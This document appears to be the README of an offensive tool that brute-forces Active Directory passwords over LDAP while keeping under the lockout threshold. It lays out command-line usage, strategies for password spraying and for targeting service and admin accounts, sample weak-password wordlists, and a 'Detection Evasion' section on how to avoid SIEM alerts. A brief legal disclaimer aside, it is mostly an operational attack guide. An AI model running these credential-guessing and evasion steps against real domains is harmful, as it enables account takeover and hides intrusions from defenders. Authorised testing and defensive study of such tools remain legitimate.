# LDAP Smart Brute Force

Smart brute force tool for Active Directory environments. Analyzes domain policies and prevents account lockouts.

## Features

- Retrieves domain password policies (lockout threshold, duration, observation window)
- Checks user lockout status and remaining attempts
- Safe mode prevents account lockout
- Supports LDAP/LDAPS
- User enumeration

## Installation

```bash
pip3 install ldap3
```

## Usage

### Check Domain Policy

```bash
python3 ldap_brute.py -d 192.168.1.10 -D corp.local -u admin -p 'Pass123' --get-policy
```

### Enumerate Users

```bash
python3 ldap_brute.py -d 192.168.1.10 -D corp.local -u admin -p 'Pass123' --enum-users
```

### Check User Status

```bash
python3 ldap_brute.py -d 192.168.1.10 -D corp.local -u admin -p 'Pass123' --check-user target
```

### Brute Force (Safe Mode)

```bash
python3 ldap_brute.py -d 192.168.1.10 -D corp.local -u admin -p 'Pass123' \
    --brute-force target \
    --wordlist passwords.txt \
    --safe-mode \
    --delay 5
```

## Parameters

```
-d, --dc-ip           Domain Controller IP
-D, --domain          Domain name (e.g., corp.local)
-u, --username        Valid domain username
-p, --password        Valid password
--ssl                 Use LDAPS (port 636)

--get-policy          Display domain password policy
--enum-users          List domain users
--check-user USER     Check user lockout status
--brute-force USER    Brute force target user

--wordlist FILE       Password wordlist file
--safe-mode           Stop before account lockout
--delay SECONDS       Delay between attempts (default: 5)
```

## How It Works

1. **Policy Analysis**: Retrieves lockout threshold, duration, and observation window
2. **User Status**: Checks current bad password count
3. **Safe Mode**: Calculates maximum safe attempts (threshold - current_count - 1)
4. **Smart Attempts**: Stops before lockout, checks status every 3 attempts

### Example

```
Lockout Threshold: 5
Current Bad Count: 2
Remaining Attempts: 3

Safe Mode ON:
Max attempts this session: 2 (stops before lockout)
```

## Strategies

### Strategy 1: Slow and Safe

```bash
# Try 3 passwords
python3 ldap_brute.py ... --brute-force user1 --wordlist top3.txt --safe-mode --delay 10

# Wait observation window (30 minutes)
sleep 1800

# Try 3 more passwords
python3 ldap_brute.py ... --brute-force user1 --wordlist next3.txt --safe-mode --delay 10
```

### Strategy 2: Distributed Attack

```bash
# Try 2 passwords per user to avoid observation window
for user in user1 user2 user3; do
    python3 ldap_brute.py ... --brute-force $user --wordlist top2.txt --delay 5
done
```

### Strategy 3: Target Prioritization

```bash
# 1. Service accounts (often weak passwords)
python3 ldap_brute.py ... --brute-force sqlsvc --wordlist service.txt

# 2. Test accounts
python3 ldap_brute.py ... --brute-force test_user --wordlist weak.txt

# 3. Admin accounts (careful!)
python3 ldap_brute.py ... --brute-force administrator --wordlist admin.txt --safe-mode --delay 10
```

## Wordlists

### Common Domain Passwords

```
Password1
Password123
Welcome1
Welcome123
P@ssw0rd
Admin123
Summer2024
Winter2024
```

### Service Account Passwords

```
Password123
Service123
Sqlserver123
P@ssw0rd
Welcome1
```

## Detection Evasion

- Use high delay values (10+ seconds)
- Try only common passwords (top 10-20)
- Wait for observation window between attempts
- Distribute attacks across multiple users
- Attack during business hours

## Security Notes

Windows logs these events:
- Event 4625: Failed logon
- Event 4740: Account lockout
- Event 4767: Account unlocked

SIEM systems may detect:
- Multiple failed attempts in short time
- Failed logins from same source
- Service accounts with failed attempts

## Legal Disclaimer

**For authorized penetration testing only.** Unauthorized use is illegal.

## Example Session

```bash
# 1. Check policy
python3 ldap_brute.py -d 192.168.1.10 -D corp.local -u admin -p Pass123 --get-policy
# Result: Threshold=5, Duration=30min, Window=30min

# 2. List users
python3 ldap_brute.py -d 192.168.1.10 -D corp.local -u admin -p Pass123 --enum-users
# Result: 10 users found

# 3. Check target
python3 ldap_brute.py -d 192.168.1.10 -D corp.local -u admin -p Pass123 --check-user sqlsvc
# Result: Bad count=0, Remaining=5

# 4. Brute force
python3 ldap_brute.py -d 192.168.1.10 -D corp.local -u admin -p Pass123 \
    --brute-force sqlsvc --wordlist service.txt --safe-mode --delay 5
# Result: Password found!
```

## Troubleshooting

**ldap3 not found**
```bash
pip3 install ldap3
```

**Invalid server address**
```bash
# Check domain name in connection output
# Use the domain shown in server info
```

**Connection timeout**
```bash
# Check DC connectivity
ping 192.168.1.10
nmap -p 389,636 192.168.1.10
```

## License

Educational purposes only.
